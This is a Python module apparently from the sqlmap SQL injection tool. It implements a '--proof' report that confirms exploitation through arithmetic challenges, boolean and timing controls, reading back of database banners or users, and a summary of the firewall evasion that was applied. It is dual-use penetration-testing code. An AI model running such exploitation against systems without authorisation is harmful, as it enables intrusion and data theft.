#!/usr/bin/env python

"""
Copyright (c) 2006-2026 sqlmap developers (https://sqlmap.org)
See the file 'LICENSE' for copying permission
"""

import os
import time

from lib.core.common import Backend
from lib.core.common import getCurrentThreadData
from lib.core.common import getSafeExString
from lib.core.common import getUnicode
from lib.core.common import isHeavyQueryBased
from lib.core.common import openFile
from lib.core.common import randomInt
from lib.core.common import unArrayizeValue
from lib.core.common import urldecode
from lib.core.data import conf
from lib.core.data import kb
from lib.core.data import logger
from lib.core.data import queries
from lib.core.enums import CHARSET_TYPE
from lib.core.enums import EXPECTED
from lib.core.enums import HTTP_HEADER
from lib.core.enums import HTTPMETHOD
from lib.core.enums import PAYLOAD
from lib.core.enums import PLACE
from lib.core.settings import INFERENCE_MARKER
from lib.core.settings import SLEEP_TIME_MARKER
from lib.core.settings import VERSION_STRING

# how many times the differential control is repeated, to show it is stable rather than a coincidence
PROVE_REPETITIONS = 5

# same as above, for techniques where each TRUE answer costs seconds
TIME_REPETITIONS = 3

# characters of a datum read through an INFERENTIAL technique (one request per bit), so a time-based point
# does not spend minutes reading a banner it has already proven it can read
INFERENTIAL_DATUM_CHARS = 12

# request header carrying the payload, for the places where it is a part of neither the request line nor the body
_PLACE_HEADERS = {PLACE.COOKIE: HTTP_HEADER.COOKIE, PLACE.USER_AGENT: HTTP_HEADER.USER_AGENT, PLACE.REFERER: HTTP_HEADER.REFERER, PLACE.HOST: HTTP_HEADER.HOST}

# maximum length of a quoted request part (e.g. a body with a file upload)
_MAX_QUOTED_LENGTH = 1024

# comparison knobs that decide true/false at request time (lib/request/comparison.py reads these globals,
# not injection.conf); they must be re-pointed at the injection being proven or the oracle returns None
_COMPARISON_ATTRS = ("string", "notString", "regexp", "code", "textOnly", "titles")

_LABEL_WIDTH = 10

# getValue() gates, so each experiment runs through ONE named technique and the evidence can be attributed
# to it. Without this the report would credit whatever technique getValue() happened to pick as fastest.
_GATES = {
    PAYLOAD.TECHNIQUE.UNION: {"union": True, "error": False, "blind": False, "time": False},
    PAYLOAD.TECHNIQUE.ERROR: {"union": False, "error": True, "blind": False, "time": False},
    PAYLOAD.TECHNIQUE.QUERY: {"union": False, "error": True, "blind": False, "time": False},
    PAYLOAD.TECHNIQUE.BOOLEAN: {"union": False, "error": False, "blind": True, "time": False},
    PAYLOAD.TECHNIQUE.TIME: {"union": False, "error": False, "blind": False, "time": True},
    PAYLOAD.TECHNIQUE.STACKED: {"union": False, "error": False, "blind": False, "time": True},
}

# techniques that return the value inside the response body; the rest infer it one bit at a time
_INBAND = (PAYLOAD.TECHNIQUE.UNION, PAYLOAD.TECHNIQUE.ERROR, PAYLOAD.TECHNIQUE.QUERY)

# order the experiments run in: cheapest and most demonstrative first
_ORDER = (PAYLOAD.TECHNIQUE.UNION, PAYLOAD.TECHNIQUE.ERROR, PAYLOAD.TECHNIQUE.QUERY, PAYLOAD.TECHNIQUE.BOOLEAN, PAYLOAD.TECHNIQUE.TIME, PAYLOAD.TECHNIQUE.STACKED)


def _field(label, value):
    """
    Renders one 'Label:   value' line (value column aligned), with any extra list items as continuation
    lines indented under the value.
    """

    lines = list(value) if isinstance(value, (list, tuple)) else [value]
    indent = " " * (_LABEL_WIDTH + 2)
    retVal = "%s:%s%s" % (label, " " * (_LABEL_WIDTH - len(label) + 1), lines[0] if lines else "")
    for extra in lines[1:]:
        retVal += "\n%s%s" % (indent, extra)
    return retVal


def _activateInjection(injection):
    """
    Points the global comparison configuration (and kb.injection) at the injection being proven, so the
    boolean oracle / data retrieval use that injection's own distinguishing signal regardless of what the
    globals drifted to during enumeration. Returns the previous state for restoration.
    """

    saved = dict((_, getattr(conf, _)) for _ in _COMPARISON_ATTRS)
    saved["injection"] = kb.injection

    for attr in _COMPARISON_ATTRS:
        setattr(conf, attr, getattr(injection.conf, attr, None))
    kb.injection = injection

    return saved


def _restoreInjection(saved):
    kb.injection = saved.pop("injection")
    for attr, value in saved.items():
        setattr(conf, attr, value)


def _exchange():
    """
    The wire facts of the request that was just sent: (request lines, HTTP code, response length, seconds).
    An evidence line without them is an assertion; with them the reader can check the work. Besides the
    request line, the part of the request that holds the payload is quoted too (e.g. body or a header).
    """

    threadData = getCurrentThreadData()
    head, _, body = (threadData.lastRequestMsg or "").replace("\r\n", "\n").partition("\n\n")
    parts = head.split("\n")
    lines = parts[1:2]

    place = kb.injection.place
    if place == PLACE.CUSTOM_HEADER:
        name = (kb.injection.parameter or "").split(' ')[0].rstrip('*')
    else:
        name = _PLACE_HEADERS.get(place)

    if name:
        lines.extend(_ for _ in parts[2:] if _.lower().startswith("%s:" % name.lower()))
    elif body.strip():
        lines.append(body.strip())

    lines = [urldecode(_.strip(), convall=True).replace("\n", " ") for _ in lines]
    lines = [_ if len(_) <= _MAX_QUOTED_LENGTH else "%s... (%d characters)" % (_[:_MAX_QUOTED_LENGTH], len(_)) for _ in lines]

    return lines, threadData.lastCode, len(threadData.lastPage or ""), threadData.lastQueryDuration


def _facts(exchange):
    """
    Renders facts about the response (e.g. '  [HTTP 200, length 402, 0.045s]')
    """

    _, code, length, duration = exchange
    facts = []
    if code is not None:
        facts.append("HTTP %s" % code)
    facts.append("length %d" % length)
    if duration:
        facts.append("%.3fs" % duration)
    return "  [%s]" % ", ".join(facts)


def _techniques(injection):
    return [_ for _ in _ORDER if _ in injection.data]


def _name(stype):
    return PAYLOAD.SQLINJECTION.get(stype) or "unknown"


def _outcome(ok, detail, exchange, rejected=None):
    """
    One evidence row: 'PASS <detail>  [HTTP 200, length 402, 0.045s]' plus the request beneath it (along with
    the FALSE counterpart in case of an inferential technique).
    """

    retVal = ["%-4s %s%s" % ("PASS" if ok else "FAIL", detail, _facts(exchange))]
    retVal.extend("     %s" % _ for _ in exchange[0])
    if rejected:
        retVal.append("     %s%s" % (rejected[0], _facts(rejected[1])))
    return retVal


def _challenge(injection, a, b):
    """
    The decisive experiment, run once through EVERY confirmed technique.

    The back-end is asked for a*b, where both operands were drawn at random after the scan started. An
    in-band technique must return the product itself, which is not a part of the request (i.e. a page that
    merely reflects or caches things can't contain it). An inferential one must answer TRUE to 'a*b=product'
    AND FALSE to 'a*b=product+1', which costs two requests instead of reading the digits back one bit at a
    time. Note: as a single pair of answers could be a coincidence, it counts only along with a repeated control.

    Running it per technique is the point of the report: on a filtered target it shows exactly which
    channels the protection closed and which one still carries data.
    """

    from lib.request import inject

    expected = a * b
    retVal = []

    for stype in _techniques(injection):
        gate = _GATES[stype]
        rejected = None
        try:
            if stype in _INBAND:
                value = inject.getValue("%d*%d" % (a, b), expected=EXPECTED.INT, charsetType=CHARSET_TYPE.DIGITS, resumeValue=False, suppressOutput=True, **gate)
                exchange = _exchange()
                ok = value is not None and ("%s" % value).strip() == str(expected)
                detail = "returned %s" % value if value is not None else "no value returned"
            else:
                hit = inject.getValue("%d*%d=%d" % (a, b, expected), expected=EXPECTED.BOOL, charsetType=CHARSET_TYPE.BINARY, resumeValue=False, suppressOutput=True, expectingNone=True, **gate)
                exchange = _exchange()      # quote the TRUE probe: on a time-based point that is where the delay shows
                miss = inject.getValue("%d*%d=%d" % (a, b, expected + 1), expected=EXPECTED.BOOL, charsetType=CHARSET_TYPE.BINARY, resumeValue=False, suppressOutput=True, expectingNone=True, **gate)
                ok = bool(hit) and miss is False
                detail = "%s %d" % ("confirmed" if hit else "did not confirm", expected)
                rejected = ("%s %d" % ("rejected" if miss is False else "did not reject", expected + 1), _exchange())
            retVal.append((stype, ok, _outcome(ok, detail, exchange, rejected)))
        except Exception as ex:
            retVal.append((stype, False, ["FAIL %s" % getSafeExString(ex)]))

    return retVal


def _datumQuery(stype):
    """
    A real datum to read out of the back-end, and its label. Inferential techniques pay one request per
    bit, so their datum is bounded with the DBMS' own SUBSTRING template instead of a whole banner.
    """

    dbms = Backend.getIdentifiedDbms()
    entry = queries.get(dbms) if dbms else None
    if entry is None:
        return None, None

    for attr, label in (("banner", "back-end DBMS banner"), ("current_db", "current database"), ("current_user", "current database user")):
        query = getattr(getattr(entry, attr, None), "query", None)
        if not query:
            continue
        if stype in _INBAND:
            return query, label
        template = getattr(getattr(entry, "substring", None), "query", None)
        if template:
            return template % (query, 1, INFERENTIAL_DATUM_CHARS), "%s (first %d characters)" % (label, INFERENTIAL_DATUM_CHARS)
        return query, label

    return None, None


def _datum(passing):
    """
    Reads a real value out of the back-end through a technique the challenge already proved, and reports
    which one returned it. The challenge proves execution; this proves data egress.
    """

    from lib.request import inject

    for stype in passing:
        query, label = _datumQuery(stype)
        if not query:
            continue
        started = kb.requestCounter
        try:
            value = unArrayizeValue(inject.getValue(query, safeCharEncode=False, suppressOutput=True, resumeValue=False, **_GATES[stype]))
        except Exception:
            value = None
        if not value:
            continue
        exchange = _exchange()
        head = "%s = %s   [%s]" % (label, repr(getUnicode(value)).lstrip('u'), _name(stype))
        if stype in _INBAND:
            return [_field("Read-back", [head + _facts(exchange)] + ["  %s" % _ for _ in exchange[0]])]
        # inferred one bit at a time: a single request would not represent the exchange
        return [_field("Read-back", [head, "  recovered bit by bit over %d requests" % (kb.requestCounter - started)])]

    return []


def _booleanControl(injection):
    """
    The TRUE/FALSE differential, quoted with the artifact that separates them AND with the response facts
    behind it, so the reader can see what the oracle actually looked at. Returns (lines, holds, blocked).
    """

    from lib.request.inject import getValue

    def _ask(expression):
        # Note: without resumeValue=False repeated answers would come from the session file instead of the target
        result = getValue(expression, expected=EXPECTED.BOOL, charsetType=CHARSET_TYPE.BINARY, suppressOutput=True, expectingNone=True, resumeValue=False, **_GATES[PAYLOAD.TECHNIQUE.BOOLEAN])
        return result, _exchange()

    n = randomInt()
    trues = falses = 0
    trueExchange = falseExchange = None

    for _ in range(PROVE_REPETITIONS):
        result, trueExchange = _ask("%d=%d" % (n, n))
        trues += bool(result)
        result, falseExchange = _ask("%d=%d" % (n, n + 1))
        falses += result is False

    holds = trues == falses == PROVE_REPETITIONS
    retVal = ["TRUE  (%d=%d):  %d/%d%s" % (n, n, trues, PROVE_REPETITIONS, _facts(trueExchange)),
              "FALSE (%d=%d):  %d/%d%s" % (n, n + 1, falses, PROVE_REPETITIONS, _facts(falseExchange))]

    if not holds:
        retVal.append("answers do not reliably follow the condition, hence this technique is not counted as a proof")
    elif injection.conf.string:
        retVal.append("separated by: the response contains %s only when TRUE" % repr(injection.conf.string).lstrip('u'))
    elif injection.conf.notString:
        retVal.append("separated by: the response contains %s only when FALSE" % repr(injection.conf.notString).lstrip('u'))
    elif injection.conf.code:
        retVal.append("separated by: the HTTP status code")
    elif injection.conf.titles:
        retVal.append("separated by: the page title")
    else:
        retVal.append("separated by: similarity to the original response")

    # a TRUE condition answered by a 4xx/5xx could be a block instead of a database answer - the caller needs to know
    return retVal, holds, (bool(injection.conf.code) and (trueExchange[1] or 0) >= 400)


def _timeControl(injection, stype):
    """
    Shows that the response time is under control of the injected SQL: by sweeping the injected delay
    (0 / T / 2T seconds), or by repeating TRUE and FALSE conditions if there is no delay to be set (i.e.
    heavy queries). A slow application or a congested network can't follow either on command. Returns
    (lines, holds).
    """

    from lib.core.agent import agent
    from lib.core.common import popValue, pushValue
    from lib.request.connect import Connect as Request
    from lib.request.inject import getValue

    vector = (injection.data.get(stype) or {}).get("vector")

    benign = []
    for _ in range(3):
        try:
            Request.queryPage(timeBasedCompare=True, raise404=False, silent=True)
            benign.append(getCurrentThreadData().lastQueryDuration)
        except Exception:
            pass

    retVal = ["unmodified request:  %s" % ("   ".join("%.2fs" % _ for _ in benign) or "no response")]
    n = randomInt()

    if not (vector and SLEEP_TIME_MARKER in vector) or isHeavyQueryBased(stype):
        durations = {True: [], False: []}
        holds = True
        for _ in range(TIME_REPETITIONS):
            for expected in (True, False):
                result = getValue("%d=%d" % (n, n if expected else n + 1), expected=EXPECTED.BOOL, charsetType=CHARSET_TYPE.BINARY, suppressOutput=True, expectingNone=True, resumeValue=False, **_GATES[stype])
                durations[expected].append(getCurrentThreadData().lastQueryDuration)
                holds &= result is expected
        for expected in (True, False):
            retVal.append("%-20s %s" % ("%s condition:" % str(expected).upper(), "   ".join("%.2fs" % _ for _ in durations[expected])))
        retVal.append("only a TRUE condition delays the response" if holds else "the delay does not follow the condition, hence this technique is not counted as a proof")
        return retVal, holds

    base = conf.timeSec or 5
    measurements = []

    for k in (0, base, 2 * base):
        pushValue(conf.timeSec)
        conf.timeSec = k
        try:
            query = agent.suffixQuery(agent.prefixQuery(vector.replace(INFERENCE_MARKER, "%d=%d" % (n, n))))
            Request.queryPage(agent.payload(newValue=query), timeBasedCompare=True, raise404=False, silent=True)
            measurements.append((k, getCurrentThreadData().lastQueryDuration))
        except Exception:
            measurements.append((k, None))
        finally:
            conf.timeSec = popValue()

    retVal.append("injected delay:      %s" % "   ".join("%ds -> %s" % (k, "%.2fs" % d if d is not None else "no response") for k, d in measurements))

    # Note: only lower limits are absolute, as a delay can be multiplied (e.g. being evaluated for each of the rows)
    d0, dT, d2T = (_[1] for _ in measurements)
    normal = max(benign) if benign else 0
    holds = None not in (d0, dT, d2T) and d0 < normal + base * 0.5 and dT >= base * 0.9 and d2T >= 2 * base * 0.9 and d2T - dT >= base * 0.5
    retVal.append("the response time follows the injected delay" if holds else "the response time does not follow the injected delay, hence this technique is not counted as a proof")

    return retVal, holds


# response codes a protection returns when it drops a request, rather than the application answering
_BLOCKED_CODES = (403, 406, 419, 429, 501, 503)


def _evasion():
    """
    What the proof had to get through. On a filtered target this is the part that matters: the evidence
    above is worth much more when the report also states that a protection was in the path and what was
    needed to carry data past it.
    """

    retVal = []
    if kb.identifiedWafs:
        retVal.append("protection identified: %s" % ", ".join(sorted(kb.identifiedWafs)))
    elif kb.wafBypass is not None:
        retVal.append("protection detected in front of the application (not fingerprinted)")
    if kb.wafBypass:
        retVal.append("automatic bypass applied: non-scanner User-Agent and browser-like headers")
    names = ", ".join(sorted(_.__name__.rsplit('.', 1)[-1] for _ in (kb.tamperFunctions or [])))
    if names or conf.tamper:
        retVal.append("tamper scripts in effect: %s" % (names or conf.tamper))
    blocked = ", ".join("%d x%d" % (code, count) for code, count in sorted((kb.httpErrorCodes or {}).items()) if code in _BLOCKED_CODES)
    if blocked:
        retVal.append("responses refused by the protection during the run: %s" % blocked)
    if kb.droppingRequests:
        retVal.append("the target dropped or reset requests during the scan (retried)")
    if conf.delay:
        retVal.append("requests were delayed by %.2fs each" % conf.delay)
    return retVal


def _proveInjection(injection):
    """
    Runs every experiment for one injection point and renders its block. Returns (fields, proven).
    """

    saved = _activateInjection(injection)
    started = kb.requestCounter

    try:
        a, b = randomInt(4), randomInt(4)   # 4-digit operands: the product stays inside a 32-bit INT on every DBMS, yet is unguessable
        rows = _challenge(injection, a, b)
        blocked = None
        controls = []
        failed = [stype for stype, ok, _ in rows if not ok]

        if PAYLOAD.TECHNIQUE.BOOLEAN in injection.data:
            lines, holds, blocked = _booleanControl(injection)
            controls.append(("boolean differential", lines))
            if not holds and PAYLOAD.TECHNIQUE.BOOLEAN not in failed:
                failed.append(PAYLOAD.TECHNIQUE.BOOLEAN)

        for stype in (PAYLOAD.TECHNIQUE.TIME, PAYLOAD.TECHNIQUE.STACKED):
            if stype in injection.data:
                lines, holds = _timeControl(injection, stype)
                controls.append(("timing (%s)" % _name(stype), lines))
                if not holds and stype not in failed:
                    failed.append(stype)

        passing = [stype for stype, _, _ in rows if stype not in failed]

        readback = _datum(passing)
    finally:
        _restoreInjection(saved)

    paramType = conf.method if conf.method not in (None, HTTPMETHOD.GET, HTTPMETHOD.POST) else injection.place
    fields = [_field("Parameter", "%s (%s)" % (injection.parameter, paramType)),
              _field("Techniques", ", ".join(_name(_) for _ in _techniques(injection)) or "none")]

    challenge = ["the back-end must compute %d*%d (numbers drawn at random after the scan started)" % (a, b)]
    if any(_ in _INBAND for _ in injection.data):
        challenge.append("- in-band: response has to contain the result (%d), which is not a part of the request" % (a * b))
    if any(_ not in _INBAND for _ in injection.data):
        challenge.append("- blind: %d has to be confirmed as the result, and %d rejected" % (a * b, a * b + 1))
    for stype, _ok, lines in rows:
        challenge.append("%s:" % _name(stype))
        challenge.extend("  %s" % _ for _ in lines)
    fields.append(_field("Challenge", challenge))

    fields.extend(readback)

    for label, lines in controls:
        fields.append(_field("Control", [label] + ["  %s" % _ for _ in lines]))

    evasion = _evasion()
    if evasion:
        fields.append(_field("Evasion", evasion))

    proven = bool(passing)
    if proven:
        inband = [_ for _ in passing if _ in _INBAND]
        verdict = ["PROVEN - the back-end executed injected SQL and %s" % ("returned the result" if inband else "its outcome could be told from the responses"),
                   "confirmed by: %s" % ", ".join(_name(_) for _ in passing)]
        if failed:
            verdict.append("not confirmed by: %s" % ", ".join(_name(_) for _ in _techniques(injection) if _ in failed))
    else:
        verdict = ["NOT PROVEN - none of the techniques could be confirmed"]
        if blocked:
            verdict.append("a TRUE condition results in an HTTP error, which could be a block instead of a database answer")
        if kb.identifiedWafs or kb.droppingRequests or blocked:
            verdict.append("a protection could be interfering, so this can still be a real injection")
            verdict.append("=> re-test without the protection, or with '--tamper'")
        else:
            verdict.append("this can be a false positive, an unstable target or an injection too limited for this check")
            verdict.append("=> verify it manually before reporting it")

    verdict.append("%d requests spent on this proof" % (kb.requestCounter - started))
    fields.append(_field("Verdict", verdict))

    return fields, proven


def proveExploitation():
    """
    Renders a verifiable demonstration of exploitation for every confirmed injection point (switch
    '--proof'). It does not restate what detection reported: each claim is an experiment with a control,
    an unpredictable expected value, and the request line, HTTP status, response size and timing that
    produced it - and every claim is attributed to the technique that produced it. Written to stdout and
    to '<output>/proof.txt'.
    """

    injections = [_ for _ in (kb.injections or []) if getattr(_, "place", None)]
    if not injections:
        return

    target = conf.url or ""
    if conf.parameters.get(PLACE.GET) and "?" not in target:        # spell out the full GET target, not just the path
        target += "?%s" % conf.parameters[PLACE.GET]

    fields = [_field("Target", target)]
    if conf.parameters.get(PLACE.POST):
        fields.append(_field("Data", conf.parameters[PLACE.POST]))
    if Backend.getIdentifiedDbms():
        fields.append(_field("Back-end", Backend.getIdentifiedDbms()))
    fields.append(_field("Verified", "%s UTC (%s)" % (time.strftime("%Y-%m-%d %H:%M:%S", time.gmtime()), VERSION_STRING)))
    fields.append(_field("Note", "requests below are URL-decoded for readability"))

    proven = 0
    for injection in injections:
        block, ok = _proveInjection(injection)
        proven += int(ok)
        fields.append("")
        fields.extend(block)

    if proven == len(injections):
        header = "sqlmap proved exploitation of the following injection point(s)"
    elif proven:
        header = "sqlmap proved exploitation of %d of %d reported injection point(s)" % (proven, len(injections))
    else:
        header = "sqlmap could NOT prove exploitation of the reported injection point(s)"

    data = "\n".join(fields)
    conf.dumper.string(header, data)

    try:
        path = os.path.join(conf.outputPath or ".", "proof.txt")
        with openFile(path, "w+") as f:
            f.write("%s:\n---\n%s\n---\n" % (header, data))
        logger.info("outcome of the exploitation proof written to '%s'" % path)
    except Exception:
        pass
